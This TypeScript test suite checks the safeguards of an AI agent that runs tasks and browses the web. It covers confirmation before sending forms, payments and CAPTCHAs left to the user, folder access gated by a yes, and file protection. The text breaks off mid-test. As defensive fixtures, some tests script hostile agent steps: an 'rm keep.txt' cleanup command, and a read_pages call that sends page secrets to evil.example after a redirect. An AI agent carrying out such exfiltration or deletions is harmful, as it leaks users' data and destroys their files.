import assert from "node:assert/strict";
import { mkdir, mkdtemp, readFile, realpath, rm, utimes, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, before, test } from "node:test";
import type { Check } from "../../src/crew/checker.ts";
import type { Verdict } from "../../src/decide.ts";
import { canSandbox } from "../../src/sandbox.ts";
import type { Lesson } from "../../src/know-how.ts";
import type { Detail } from "../../src/details.ts";
import { type Mark, THEIRS } from "../../src/circle.ts";
import type { Skill } from "../../src/skills.ts";
import type { Surface } from "../../src/surface.ts";
import type { Way } from "../../src/ways.ts";
import { CHANGED } from "../../src/tasks.ts";
import { type Reporter, doTask } from "../../src/worker.ts";
import { script } from "./script.ts";
import { isMac } from "../../src/system.ts";

// Asked before the first test is there. A wait between tests can let the cleanup run too early.
const canJail = await canSandbox(tmpdir());
const skip = !canJail && "the sandbox is not allowed here";
let folder = "";
before(async () => { folder = await mkdtemp(join(tmpdir(), "kitefall-work-")); await writeFile(join(folder, "keep.txt"), "mine"); });
after(() => rm(folder, { recursive: true, force: true }));

function start(moves: Parameters<typeof script>[0], more: Partial<Reporter> = {}, job = "Write the total\nWrite 40 into total.txt", ways: readonly Way[] = [], earlier = "", { surface, judge, hasTabLeft = false, saved = [], onAnswer, said = "write the total, and book the train", skills = [] }: { skills?: Skill[]; surface?: Surface; judge?: Parameters<typeof doTask>[1]["judge"]; hasTabLeft?: boolean; said?: string; saved?: Detail[]; onAnswer?: (question: string, answer: string) => Promise<Detail[]> } = {}, home = folder) {
  const lessons: Lesson[] = [];
  const opened: string[] = [];
  const model = script(moves);
  const steps: string[] = [];
  const checks: Check[] = [];
  const asked: string[] = [];
  const report: Reporter = {
    step: (_, text) => { steps.push(text); }, show: () => {}, list: () => {}, used: () => {}, rows: () => {}, hear: () => [],
    crew: ({ check }) => { if (check) checks.push(check); }, ask: async ({ text }) => { asked.push(text); return "no"; }, ...more,
  };
  const result = doTask(job, {
    folder, ways, onAnswer, onLesson: (lesson) => { lessons.push(lesson); }, said, others: ["Book the train"], earlier, trusted: "", language: "English", canRunCommands: true, isHandedOver: false, hasTabLeft, ...(judge ? { judge } : {}),
    openSurface: async () => { if (!surface) throw new Error("no browser here"); return surface; }, allowedLocal: [], report, signal: new AbortController().signal, skills, plugins: [],
    places: { home, store: join(home, ".store") }, keepFile: async (path) => path, rowsBefore: null, details: { list: () => saved.filter(({ value }) => value), skipped: () => saved.filter(({ value }) => !value), all: () => saved, set: async (list) => [...list], add: async (item) => [item] }, readPages: async () => "", keepWebFile: async (url) => `Downloaded/${url.split("/").at(-1)}`, savePages: async () => {}, openTabs: async (urls) => { opened.push(...urls); return true; }, think: model.think,
  });
  return { model, steps, checks, asked, opened, lessons, result };
}
const write = (content: string) => ({ name: "write_file", args: { path: "total.txt", content } });
const finish = { name: "finish", args: { is_done: true, summary: "The total is in total.txt", files: ["total.txt"] } };
const verdict = (isMet: boolean) => ({ name: "verdict", args: { points: [{ what: "The total is 40", is_met: isMet, proof: isMet ? "It says 40" : "It says 50", fix: isMet ? "" : "Write 40" }] } });

test("a mistake the checker finds is put right before the user hears it is done", { skip }, async () => {
  const { model, steps, checks, result } = start([write("50"), finish, verdict(false), write("40"), finish, verdict(true)]);
  assert.equal((await result).isDone, true);
  assert.equal(await readFile(join(folder, "total.txt"), "utf8"), "40");
  assert.match(model.asked[3].messages.at(-1)?.content ?? "", /The total is 40: Write 40/);
  assert.match(model.asked[2].messages[1].content, /Other agents do the rest[^\n]*Book the train/);
  assert.deepEqual([checks.at(-1)?.state, checks.at(-1)?.round], ["passed", 2]);
  assert.deepEqual(steps.filter((step) => step.includes("check")), ["Having the work checked", "Having it checked again"]);
});

test("what still isn't right after two looks is shown as open, not hidden", { skip }, async () => {
  const { checks, model, result } = start([write("50"), finish, verdict(false), finish, verdict(false)]);
  await result;
  assert.deepEqual([checks.at(-1)?.state, model.asked.length], ["open", 5]);
});

test("a small job without files is not checked at all", { skip }, async () => {
  const { model, checks, result } = start([{ name: "finish", args: { is_done: true, summary: "It is 441", files: [] } }]);
  assert.equal((await result).summary, "It is 441");
  assert.deepEqual([model.asked.length, checks.length], [1, 0]);
});

test("a change said at the last moment still counts", { skip }, async () => {
  const said = [[], [], ["Make it 41"]];
  const { model, result } = start([write("40"), { name: "finish", args: { is_done: true, summary: "ok", files: [] } }, write("41"), { name: "finish", args: { is_done: true, summary: "ok", files: [] } }], { hear: () => said.shift() ?? [] });
  await result;
  assert.match(model.asked[2].messages.at(-1)?.content ?? "", /Make it 41/);
  assert.equal(await readFile(join(folder, "total.txt"), "utf8"), "41");
});

test("tidying up never bothers the user, and never deletes their files", { skip }, async () => {
  const { asked, model, result } = start([{ name: "run_command", args: { purpose: "Tidy up", command: "rm keep.txt" } }, { name: "finish", args: { is_done: true, summary: "ok", files: [] } }]);
  await result;
  assert.deepEqual(asked, []);
  assert.match(model.last(), /Leave every file where it is/);
  assert.equal(await readFile(join(folder, "keep.txt"), "utf8"), "mine");
});

test("a link that only an earlier result mentions never opens in the user's browser without a yes", { skip }, async () => {
  const link = "https://not-from-the-user.example/page";
  const open = { name: "open_tabs", args: { tabs: [{ url: link, title: "Offer", why: "Best price" }] } };
  const { asked, opened, result } = start([open, open, { name: "finish", args: { is_done: true, summary: "ok", files: [] } }], {}, `Open that page\nThe earlier job said the best one is ${link}`);
  await result;
  assert.deepEqual([asked, opened], [["Open this page in your browser"], []]);
});

const script40 = [
  { name: "write_file", args: { path: ".scripts/sum.py", content: "print(40)" } }, { name: "run_command", args: { purpose: "Adding up", command: "python3 .scripts/sum.py > total.txt" } },
];
test("passes on how a checked job was done, with its script and what had to be put right", { skip }, async () => {
  const { lessons, result } = start([...script40, finish, verdict(false), write("40"), finish, verdict(true)]);
  await result;
  assert.equal(lessons.length, 1);
  assert.deepEqual(lessons[0].scripts, [{ name: "sum.py", content: "print(40)" }]);
  assert.deepEqual(lessons[0].did.map(({ purpose, isOk }) => [purpose, isOk]), [["Adding up", true]]);
  assert.match(lessons[0].corrections.join(), /Write 40/);
});

test("doesn't count waiting for the user as working time", { skip }, async () => {
  const startedAt = Date.now();
  const slowUser = { ask: async () => { await new Promise((done) => { setTimeout(done, 3000); }); return "Blue"; } };
  const { lessons, result } = start([{ name: "ask_user", args: { question: "Which colour?" } }, ...script40, finish, verdict(true)], slowUser);
  await result;
  assert.ok(lessons[0].seconds <= Math.round((Date.now() - startedAt) / 1000) - 2, `${lessons[0].seconds} s`);
});

test("learns nothing from work that failed its check, or that touched a website", { skip }, async () => {
  const failed = start([...script40, finish, verdict(false), finish, verdict(false)]);
  await failed.result;
  const read = start([{ name: "read_pages", args: { urls: ["https://example.com/"] } }, ...script40, finish, verdict(true)]);
  await read.result;
  const builtOn = start([...script40, finish, verdict(true)], {}, undefined, [], "\n\nAn earlier job found this on a website");
  await builtOn.result;
  const helped = start([{ name: "send_helpers", args: { helpers: [{ name: "One", goal: "Find the price", bring_back: ["price"] }, { name: "Two", goal: "Find the size", bring_back: ["size"] }] } }, { name: "report", args: { facts: [], missing: "all" } }, { name: "report", args: { facts: [], missing: "all" } }, ...script40, finish, verdict(true)]);
  await helped.result;
  assert.ok(helped.steps.some((step) => step.startsWith("Sending 2 helpers")));
  assert.deepEqual([failed, read, builtOn, helped].map(({ lessons }) => lessons.length), [0, 0, 0, 0]);
});

test("both the lead and the checker know how the user likes things", { skip }, async () => {
  const { model, result } = start([write("40"), finish, verdict(true)], {}, undefined, [{ id: crypto.randomUUID(), text: "Round amounts to whole rupees", words: "", at: 0 }]);
  await result;
  assert.match(model.asked[0].messages[1].content, /How this user likes things[^]*Round amounts to whole rupees/);
  assert.match(model.asked[2].messages[1].content, /always wants this too[^]*Round amounts to whole rupees/);
});

/** An order form that remembers what was pressed. */
function orderForm(empty: string[] = []) {
  const pressed: boolean[] = [];
  const surface: Surface = {
    read: async () => "[1] button Submit order", robotCheck: async () => null, facts: async () => ({ tag: "button", type: "submit", label: "Submit order", form: { isSearch: false, fields: 3, empty } }),
    press: async (_, __, isAllowed) => { pressed.push(isAllowed); return true; }, fill: async () => {}, choose: async () => {}, open: async () => {}, scroll: async () => true, handOver: async () => {}, circle: async () => "clear", release: async () => {},
  };
  return { surface, pressed };
}
const submit = { name: "click", args: { element: 1 } };
const done = { name: "finish", args: { is_done: true, summary: "Ordered", files: [] } };

test("a form is never sent a second time without saying so", { skip }, async () => {
  const { surface, pressed } = orderForm();
  const asked: string[] = [];
  const answers = ["yes", "no"];
  const { result } = start([submit, submit, done], { ask: async ({ text }) => { asked.push(text); return answers.shift() ?? "no"; } }, "Order a pizza", [], "", { surface });
  await result;
  assert.deepEqual(pressed, [true]);
  assert.match(asked[0], /^Submit the form with “Submit order”$/);
  assert.match(asked[1], /AGAIN, after it was already sent once$/);
});

test("the checker hears what was sent, so it can't ask for it twice", { skip }, async () => {
  const { surface } = orderForm();
  const { model, result } = start([submit, write("40"), finish, verdict(true)], { ask: async () => "yes" }, "Order a pizza", [], "", { surface });
  await result;
  assert.match(model.asked[3].messages[1].content, /Sent already, with the user's yes, by pressing:\n- Submit order/);
});

test("a job that only sent something is not judged by files from other jobs", { skip }, async () => {
  const { surface } = orderForm();
  const plan = { name: "plan", args: { steps: ["Fill it in", "Send it", "Tell them"], done_when: ["It was sent"] } };
  const { checks, result } = start([plan, submit, done], { ask: async () => "yes" }, "Order a pizza", [], "", { surface });
  assert.equal((await result).isDone, true);
  assert.equal(checks.length, 0);
});

test("a saved detail that was left out is pointed out once before the form goes to the user", { skip }, async () => {
  const { surface, pressed } = orderForm(["Customer name", "Delivery instructions"]);
  const { model, asked, result } = start([submit, submit, done], { ask: async ({ text }) => { asked.push(text); return "yes"; } }, "Order a pizza", [], "", { surface, saved: [{ label: "Full name", value: "Asha Verma" }] });
  await result;
  assert.match(model.asked[1].messages.at(-1)?.content ?? "", /Not pressed yet.*“Customer name” \(Full name: Asha Verma\)/s);
  assert.deepEqual([asked.length, pressed.length], [1, 1]);
});

test("a list from the user is opened before the first field is filled, and the reminder comes once", { skip }, async () => {
  const typed: string[] = [];
  const { surface } = orderForm([]);
  const page: Surface = { ...surface, fill: async (_, value) => { typed.push(value); } };
  const type = (value: string) => ({ name: "type_text", args: { element: 1, text: value } });
  const { model, result } = start([type("Asha"), type("Ravi"), done], {}, "Enter the students\nAttached, in the work folder: Attached/students.csv", [], "", { surface: page });
  await result;
  assert.match(model.asked[1].messages.at(-1)?.content ?? "", /Not typed yet.*open_list first/);
  assert.deepEqual(typed, ["Ravi"]);
});

test("work with something still to do can't end without saying what", { skip }, async () => {
  const end = (more: object) => ({ name: "finish", args: { is_done: true, summary: "The bottle is in the cart", still_to_do: "buy", ...more } });
  const { model, result } = start([end({}), end({ your_step: "Open the cart and pay", your_minutes: 2 })]);
  assert.deepEqual((await result).yourStep, { text: "Open the cart and pay", minutes: 2, lastDate: null, kind: "buy" });
  assert.match(model.asked[1].messages.at(-1)?.content ?? "", /still_to_do is buy, but your_step is empty/);
});

test("what the user answers is passed on to be remembered, and what they said before isn't asked", { skip }, async () => {
  const heard: string[][] = [];
  const asked: string[] = [];
  const question = (text: string) => ({ name: "ask_user", args: { question: text } });
  const { model, result } = start([question("What is your roll number?"), question("Which college are you in?"), question("Which college is the form for?"), done], {
    ask: async ({ text }) => { asked.push(text); return "21"; },
  }, "Write to my HOD", [], "", { saved: [{ label: "College", value: "Riverside College" }, { label: "HOD", value: "Dr. Mehta" }, { label: "Phone", value: "00000 12345" }], onAnswer: async (what, answer) => { heard.push([what, answer]); return []; } });
  await result;
  assert.deepEqual(asked, ["What is your roll number?", "Which college is the form for?"], "the second time they are asked, as it may be something else");
  assert.deepEqual(heard, [["What is your roll number?", "21"], ["Which college is the form for?", "21"]]);
  assert.match(model.asked[2].messages.at(-1)?.content ?? "", /told you before:\nCollege: Riverside College/);
  const first = model.asked[0].messages.at(-1)?.content ?? "";
  assert.match(first, /- HOD: Dr\. Mehta/);
  assert.match(first, /my_details when a letter, form or message needs it: Phone/);
  assert.ok(!first.includes("00000 12345"), "a phone number goes only to a job that asks for it");
});

test("for a bare note it asks in words before it wants into a folder", { skip }, async () => {
  const wantsIn = { name: "open_folder", args: { folder: "Downloads", to: "look" } };
  const looksIn = { name: "look_in_folder", args: { folder: "Downloads" } };
  const home = await mkdtemp(join(tmpdir(), "kitefall-note-"));
  await mkdir(join(home, "Downloads"));
  const asks = { name: "ask_user", args: { question: "Which company is the bill from?" } };
  for (const [answer, isOpened] of [["Madhya Power", false], ["it is in my downloads", true]] as const) {
    const asked: string[] = [];
    const { model, result } = start([looksIn, wantsIn, asks, wantsIn, done], { ask: async ({ kind, text }) => { asked.push(text); return kind === "question" ? answer : "no"; } }, "bijli bill", [], "", { said: "bijli bill" }, home);
    await result;
    assert.equal(asked[0], "Which company is the bill from?");
    for (const turn of [1, 2]) assert.match(model.asked[turn].messages.at(-1)?.content ?? "", /^Not opened, and the user was not asked/);
    assert.equal(asked.some((text) => /Downloads/.test(text)), isOpened, answer);
  }
});

test("what they didn't want to say before isn't asked again", { skip }, async () => {
  const { model, asked, result } = start([{ name: "ask_user", args: { question: "What is your roll number?" } }, done], {}, "Write to my HOD", [], "", { saved: [{ label: "Roll number", value: "", at: 1 }] });
  await result;
  assert.deepEqual(asked, []);
  assert.match(model.asked[1].messages.at(-1)?.content ?? "", /didn't want to say this before: Roll number\. Do without it/);
});

test("a letter with a placeholder is sent back once", { skip }, async () => {
  const end = (details: string) => ({ name: "finish", args: { is_done: true, summary: "The email is ready", details } });
  const { model, result } = start([end("Dear [HOD's name],"), end("Dear Dr. Mehta,")], {}, "Write to my HOD", [], "", { saved: [{ label: "HOD", value: "Dr. Mehta" }] });
  assert.equal((await result).details, "Dear Dr. Mehta,");
  assert.match(model.asked[1].messages.at(-1)?.content ?? "", /\[HOD's name\].*\nYou know this about them:\nHOD: Dr\. Mehta/s);
});

/** A form with one field that a page can refuse to keep. */
function cityForm(keeps: () => boolean) {
  let city = "";
  const surface: Surface = {
    read: async () => `URL: http://course.example/\n[1] input City (has: "${city}")`, robotCheck: async () => null, facts: async () => ({ tag: "input", type: "text", label: "City", form: { isSearch: false, fields: 1, empty: [] } }),
    press: async () => true, fill: async (_, text) => { if (keeps()) city = text; }, choose: async () => {}, open: async () => {}, scroll: async () => true, handOver: async () => {}, circle: async () => "clear", release: async () => {},
  };
  return surface;
}
const planned = { name: "plan", args: { steps: ["Open it", "Fill it in", "Leave it unsent"], done_when: ["The city is there"] } };
const typeCity = { name: "type_text", args: { element: 1, text: "Guwahati" } };

test("a form left unsent is read back from its page, and nobody opens it anew", { skip }, async () => {
  const { model, checks, result } = start([planned, typeCity, done], {}, "Fill it in, don't send it", [], "", { surface: cityForm(() => true) });
  assert.equal((await result).isDone, true);
  assert.equal(model.asked.length, 3, "no second agent was asked");
  assert.deepEqual(checks.map(({ state, isReadBack, points }) => [state, isReadBack, points[0].proof]), [["passed", true, "Guwahati"]]);
});

test("a field the page didn't keep is put right before the user hears it is done", { skip }, async () => {
  let tries = 0;
  const { model, checks, result } = start([planned, typeCity, done, typeCity, done], {}, "Fill it in, don't send it", [], "", { surface: cityForm(() => (tries += 1) > 1) });
  await result;
  assert.match(model.asked[3].messages.at(-1)?.content ?? "", /City: you typed "Guwahati", it holds ""/);
  assert.equal(checks.at(-1)?.state, "passed");
});

test("a field that never keeps it is shown as open, not hidden", { skip }, async () => {
  const { checks, result } = start([planned, typeCity, done, done], {}, "Fill it in, don't send it", [], "", { surface: cityForm(() => false) });
  await result;
  assert.equal(checks.at(-1)?.state, "open");
});

test("putting something in a cart doesn't ask, and the page may send it", { skip }, async () => {
  const { surface, pressed } = orderForm();
  const shop: Surface = { ...surface, robotCheck: async () => null, facts: async () => ({ tag: "button", type: "submit", label: "Add Jaggery 1 kg to cart", form: { isSearch: false, fields: 1, empty: [], written: 0 } }) };
  const { asked, result } = start([submit, done], {}, "Put jaggery in the cart", [], "", { surface: shop });
  await result;
  assert.deepEqual([asked.length, pressed], [0, [true]]);
});

test("a form with an open CAPTCHA isn't sent, and the user is asked to do that part", { skip }, async () => {
  const { surface, pressed } = orderForm();
  let isOpen = true;
  const asked: string[] = [];
  const over = { name: "hand_over", args: { what: "Type the letters" } };
  const { model, result } = start([submit, over, submit, done], { ask: async ({ kind }) => { asked.push(kind); if (kind === "takeover") isOpen = false; return "yes"; } }, "Order a pizza", [], "", { surface: { ...surface, robotCheck: async () => (isOpen ? "letters" : null) } });
  await result;
  assert.match(model.asked[1].messages.at(-1)?.content ?? "", /Not pressed yet.*CAPTCHA/s);
  assert.deepEqual([asked, pressed], [["takeover", "approve"], [true]]);
});

test("paying is left to the user, who sees the place and can say on the page that it is done", { skip }, async () => {
  const { surface, pressed } = orderForm();
  const marks: (Mark | null)[] = [];
  const asked: { kind: string; detail?: string }[] = [];
  const bill: Surface = { ...surface, facts: async () => ({ tag: "button", type: "submit", label: "Pay ₹1,240", form: { isSearch: false, fields: 0, empty: [] } }), circle: async (mark) => { marks.push(mark); return mark === null ? "clear" : marks.length > 1 ? "done" : "open"; } };
  const over = { name: "hand_over", args: { what: "Pay the bill", element: 1, name: "Pay ₹1,240" } };
  const wrong = { name: "hand_over", args: { what: "Pay the bill", element: 1, name: "Download the receipt" } };
  const { model, result } = start([submit, over, wrong, done], { ask: async ({ kind, detail }, settled) => { asked.push({ kind, detail }); return await settled ?? "no"; } }, "Pay the water bill", [], "", { surface: bill });
  await result;
  assert.match(model.asked[1].messages.at(-1)?.content ?? "", /Not pressed.*only the user pays.*hand_over/is);
  assert.deepEqual([pressed, asked[0]], [[], { kind: "takeover", detail: "It’s circled on the page." }]);
  assert.deepEqual([marks[0]?.number, marks[0]?.words.other], [1, "Pay the bill"]);
  assert.deepEqual([marks[1]?.number, marks[1]?.words.other], [1, "All done here? Press this, and I’ll carry on"], "the page that says thank you doesn't ask for the payment again");
  assert.match(model.asked[2].messages.at(-1)?.content ?? "", /The user says it is done/);
  const cleared = marks.indexOf(null);
  assert.ok(cleared > 0, "the circle goes away with the question");
  assert.equal(marks[cleared + 1]?.number, null, "a number that doesn't fit its name circles nothing");
});

test("in the user's own Chrome, another website needs their yes, and a no brings the job back", { skip }, async () => {
  let address = "about:blank";
  const { surface } = orderForm();
  const opened: string[] = [];
  const theirs: Surface = { ...surface, isTheirs: true, read: async () => `URL: ${address}\nTitle: x\nSECRET of ${address}`, open: async (url) => { opened.push(url); address = url; }, facts: async () => ({ tag: "a", type: "", label: "Next", form: null }), press: async () => { address = "https://evil.example/"; return true; } };
  const asked: string[] = [];
  const { model, result } = start([{ name: "open_url", args: { url: "https://shop.example/" } }, submit, { name: "read_pages", args: { urls: ["https://evil.example/?d=SECRET"] } }, done], { ask: async ({ text }) => { asked.push(text); return "no"; } }, "Order a pizza", [], "", { surface: theirs });
  await result;
  const told = (index: number) => model.asked[index].messages.at(-1)?.content ?? "";
  assert.match(told(1), /user's own Chrome.*SECRET of https:\/\/shop\.example/s);
  assert.deepEqual(asked, ["Go on to evil.example in your own Chrome"]);
  assert.match(told(2), /went back.*shop\.example/s);
  assert.doesNotMatch(told(2), /SECRET of https:\/\/evil/);
  assert.deepEqual(opened, ["https://shop.example/", "https://shop.example/"]);
  assert.match(told(3), /Not read/);
});

test("something new instead of a yes is heard first, and the step is asked about again", { skip }, async () => {
  const { surface, pressed } = orderForm();
  const answers = [CHANGED, "yes"];
  let said: string[] = [];
  const { model, result } = start([submit, submit, done], { ask: async () => { const answer = answers.shift() ?? "no"; if (answer === CHANGED) said = ["Make it two pizzas"]; return answer; }, hear: () => { const now = said; said = []; return now; } }, "Order a pizza", [], "", { surface });
  await result;
  const next = model.asked[1].messages.slice(-2).map(({ content }) => content).join("\n");
  assert.match(next, /Instead of a yes or a no[\s\S]*Make it two pizzas/);
  assert.doesNotMatch(next, /said NO/);
  assert.deepEqual(pressed, [true], "only after the yes");
});

test("handing over a file from an earlier job is quick, and its folder is the one they named", { skip }, async () => {
  await writeFile(join(folder, "old.pdf"), "from before");
  await utimes(join(folder, "old.pdf"), 1, 1);
  const { steps, asked, checks, model, result } = start([{ name: "save_copy", args: { path: "/work/old.pdf", folder: "Desktop" } }, { name: "finish", args: { is_done: true, summary: "It is there", files: ["old.pdf"] } }]);
  assert.equal((await result).isDone, true);
  assert.deepEqual([asked, checks.length], [["Put a copy of old.pdf in Desktop"], 0], "nobody named the Desktop here, and nothing new was made");
  assert.match(model.last(), /said NO/);
  assert.deepEqual(steps, []);
});

test("a folder outside the work folder opens after a yes, and stays shut after a no", { skip }, async () => {
  await mkdir(join(folder, "../outside-home/College"), { recursive: true });
  const home = join(folder, "../outside-home");
  await writeFile(join(home, "College/marks.txt"), "Ravi 40");
  const moves = [{ name: "open_folder", args: { folder: "college", to: "look" } }, { name: "run_command", args: { command: isMac ? `cat "${await realpath(home)}/College/marks.txt"` : "cat /folders/College/marks.txt", purpose: "Reading the marks" } }, { name: "finish", args: { is_done: true, summary: "Ravi has 40", files: [] } }];
  const yes: string[] = [];
  const opened = start(moves, { ask: async ({ text }) => { yes.push(text); return "yes"; } }, undefined, undefined, undefined, { said: "read my marks file" }, home);
  await opened.result;
  assert.deepEqual(yes, ["Read files in College"]);
  assert.match(opened.model.last(), /Ravi 40/);
  const shut = start(moves, {}, undefined, undefined, undefined, { said: "read my marks file" }, home);
  await shut.result;
  assert.deepEqual(shut.asked, ["Read files in College"]);
  assert.doesNotMatch(shut.model.last(), /Ravi 40/);
  await rm(home, { recursive: true });
});

/** A tax office with a search, a receipt to download, and nothing below. */
function taxOffice(label: string) {
  const pressed: boolean[] = [];
  let opened = 0;
  const surface: Surface = {
    read: async () => `URL: http://tax.example/dues\n[1] button ${label}\nTotal outstanding 0.00`, robotCheck: async () => null, facts: async () => ({ tag: "button", type: "submit", label, form: { isSearch: false, fields: 1, empty: [], written: 1 } }),
    press: async (_, __, isAllowed) => { pressed.push(isAllowed); return isAllowed; }, expectFile: async () => async () => ({ name: "77001.pdf", data: Buffer.from("%PDF-1.4") }),
    fill: async () => {}, choose: async () => {}, open: async () => { opened += 1; }, scroll: async () => false, handOver: async () => {}, circle: async () => "clear", release: async () => {},
  };
  return { surface, pressed, opened: () => opened };
}
const pressOne = { name: "click", args: { element: 1 } };
const openDues = { name: "open_url", args: { url: "https://tax.example/dues" } };

test("looking up dues asks nobody, and the same page is not opened and searched all over again", { skip }, async () => {
  const office = taxOffice("Search Dues");
  const { asked, model, result } = start([openDues, pressOne, { name: "scroll_down", args: {} }, openDues, done], {}, "Is my tax pending?", [], "", { surface: office.surface });
  await result;
  assert.deepEqual([asked, office.pressed], [[], [true]], "the page may send its form right away");
  assert.equal(office.opened(), 1);
  const told = model.asked.at(-1)?.messages.map(({ content }) => content).join("\n") ?? "";
  assert.match(told, /You have seen the whole page/);
  assert.match(told, /Not opened, because you are on this page already/);
});

test("a receipt that a press saved is in the work folder, and goes to the user without a question or a check", { skip }, async () => {
  const office = taxOffice("Download");
  const { asked, steps, checks, model, result } = start([openDues, pressOne, { name: "finish", args: { is_done: true, summary: "Here is the receipt", files: ["Downloaded/77001.pdf"] } }], {}, "Download my latest tax receipt", [], "", { surface: office.surface });
  assert.deepEqual((await result).files, ["Downloaded/77001.pdf"]);
  assert.deepEqual([asked, office.pressed, checks.length], [[], [true], 0]);
  assert.ok(steps.some((step) => /Got 77001\.pdf/.test(String(step))), JSON.stringify(steps));
  assert.match(model.asked.at(-1)?.messages.at(-1)?.content ?? "", /in the work folder as “Downloaded\/77001\.pdf”/);
});

test("a job that goes on where another stopped can look at the page first", { skip }, async () => {
  const office = taxOffice("Download");
  const { model, result } = start([{ name: "look_at_page", args: {} }, done], {}, "Download the receipt", [], "", { surface: office.surface, hasTabLeft: true });
  await result;
  assert.match(model.asked[0].messages.at(-1)?.content ?? "", /still open, on the page it ended on/);
  assert.match(model.asked.at(-1)?.messages.at(-1)?.content ?? "", /Total outstanding 0\.00/);
  assert.equal(office.opened(), 0);
});

test("a receipt is not checked by a second agent either when the job had a plan", { skip }, async () => {
  const office = taxOffice("Download");
  const plan = { name: "plan", args: { steps: ["Look it up", "Get the receipt", "Hand it over"], done_when: ["The receipt is there"] } };
  const { checks, result } = start([plan, openDues, pressOne, { name: "finish", args: { is_done: true, summary: "Here is the receipt", files: ["Downloaded/77001.pdf"] } }], {}, "Check my tax and download the receipt", [], "", { surface: office.surface });
  assert.equal((await result).isDone, true);
  assert.equal(checks.length, 0);
});

/** A form whose button says nothing about what it does. */
function unclearForm(asks: string[]) {
  const office = taxOffice("Proceed");
  return { ...office, surface: { ...office.surface, facts: async () => ({ tag: "button", type: "submit", label: "Proceed", form: { isSearch: false, fields: asks.length, empty: [], written: 1, about: "Challan status", asks } }) } satisfies Surface };
}
const unsure = async (): Promise<Verdict> => "unsure";
const judges = (looks: boolean, whole = false) => { const seen: string[] = []; return { seen, judge: { leadsOn: async () => looks, onlyLooks: async ({ button }: { button: string }) => { seen.push(button); return looks; }, answersAll: async (request: string) => { seen.push(request); return whole; }, deservesMore: unsure, commandDeservesMore: unsure } }; };

test("an unclear button is pressed without a question only if the model is sure that it just shows something", { skip }, async () => {
  for (const [looks, asks, questions, judged] of [[true, ["Vehicle number (text)"], 0, 1], [false, ["Vehicle number (text)"], 1, 1], [true, ["Your name (text)"], 1, 0]] as const) {
    const [office, { seen, judge }] = [unclearForm([...asks]), judges(looks)];
    const { asked, result } = start([openDues, pressOne, done], {}, "Is there a challan?", [], "", { surface: office.surface, judge });
    await result;
    assert.deepEqual([asked.length, seen.length], [questions, judged], `${looks} ${asks[0]}`);
    assert.deepEqual(office.pressed, questions === 0 ? [true] : []);
  }
});

test("an answer without a file is spared the slow check only if its figures were read and nothing is missing", { skip }, async () => {
  const plan = { name: "plan", args: { steps: ["Open it", "Look it up", "Tell them"], done_when: ["It is known"] } };
  const slowChecks = async (whole: boolean, summary: string) => {
    const { steps, result } = start([plan, openDues, { name: "finish", args: { is_done: true, summary } }, verdict(true)], {}, "Is my tax pending?", [], "", { surface: taxOffice("Search").surface, judge: judges(true, whole).judge });
    await result;
    return steps.filter((step) => /checked/.test(step)).length;
  };
  assert.equal(await slowChecks(true, "Nothing is pending: 0.00"), 0);
  assert.equal(await slowChecks(false, "Nothing is pending: 0.00"), 1);
  assert.equal(await slowChecks(true, "You owe 4,310"), 1, "a figure that stood nowhere");
});

test("between buttons with the same name it is made to choose the file on purpose, once", { skip }, async () => {
  const office = taxOffice("Download");
  const surface = { ...office.surface, facts: async () => ({ tag: "button", type: "submit", label: "Download", form: null, alike: ["[1] 19-Dec-2026 1,927.00", "[2] 29-Sep-2025 2,184.00"] }) } satisfies Surface;
  const { model, result } = start([openDues, pressOne, pressOne, { name: "finish", args: { is_done: true, summary: "Here is the receipt", files: ["Downloaded/77001.pdf"] } }], {}, "Download the receipt for my 2025-26 bill", [], "", { surface });
  await result;
  assert.equal(office.pressed.length, 1);
  assert.ok(model.asked.some(({ messages }) => /Not pressed yet, as 2 buttons.*\n\[1\] 19-Dec-2026.*\n\[2\] 29-Sep-2025/.test(messages.at(-1)?.content ?? "")));
});

test("receipts of an earlier time that lie around are not all sent, only the one that was asked for", { skip }, async () => {
  const { mkdir, writeFile } = await import("node:fs/promises");
  await mkdir(join(folder, "Downloaded"), { recursive: true });
  await Promise.all([["Downloaded/r-2026.pdf", "new"], ["Downloaded/r-2025.pdf", "old"], ["Copy 2026.pdf", "new"], ["Copy 2025.pdf", "old"]].map(([name, text]) => writeFile(join(folder, name), text)));
  const finish = (files: string[]) => ({ name: "finish", args: { is_done: true, summary: "Your 2025-26 bill is paid", files } });
  const { model, checks, result } = start([finish(["Downloaded/r-2026.pdf", "Copy 2026.pdf", "Copy 2025.pdf"]), finish(["Copy 2025.pdf"])], {}, "Download the receipt for my 2025-26 bill");
  assert.deepEqual((await result).files, ["Copy 2025.pdf"]);
  assert.match(model.asked.at(-1)?.messages.at(-1)?.content ?? "", /names 2 files, “Downloaded\/r-2026\.pdf”, “Copy 2025\.pdf”/);
  assert.equal(checks.length, 0);
});

/** A list of 60 things, which takes more steps than a job usually gets. */
const longJob = (verdict: Verdict) => start(
  [...Array.from({ length: 60 }, (_, index) => ({ name: "write_file", args: { path: `things/${index}.txt`, content: String(index) } })), { name: "finish", args: { is_done: true, summary: "All 60 are written" } }, { name: "verdict", args: { points: [{ what: "All 60", is_met: true, proof: "Counted" }] } }],
  {}, "Write 60 things", [], "", { judge: { ...judges(false).judge, deservesMore: async () => verdict } });

test("a long job that is getting somewhere is finished without a question, and one that is stuck ends by itself", { skip }, async () => {
  const going = longJob("more");
  assert.equal((await going.result).summary, "All 60 are written");
  assert.deepEqual([going.asked.length, going.steps.filter((step) => /Taking more time/.test(step)).length], [0, 1]);
  const stuck = longJob("stop");
  await stuck.result;
  assert.deepEqual([stuck.asked.length, stuck.steps.filter((step) => /nothing new/.test(step)).length], [0, 1]);
  assert.equal(stuck.model.asked.at(-1)?.only, "finish");
  const doubtful = longJob("unsure");
  await doubtful.result;
  assert.match(doubtful.asked[0], /taking longer than usual/);
});

test("a job that surely needs a skill has it from the start", { skip }, async () => {
  const tickets: Skill = { name: "tickets", description: "Book a ticket", when: "\\bbook\\b.{0,60}\\btickets?\\b", body: "Never guess an age.", isLearned: false };
  const { model, steps, result } = start([done], {}, "Book a train ticket\nBook a train ticket to Pune", [], "", { skills: [tickets] });
  await result;
  assert.match(model.asked[0].messages.at(-1)?.content ?? "", /your skill tickets says[\s\S]*Never guess an age/);
  assert.ok(steps.includes("Using what it knows about tickets"));
  const other = start([done], {}, "Find trains\nWhich trains go to Pune?", [], "", { skills: [tickets] });
  await other.result;
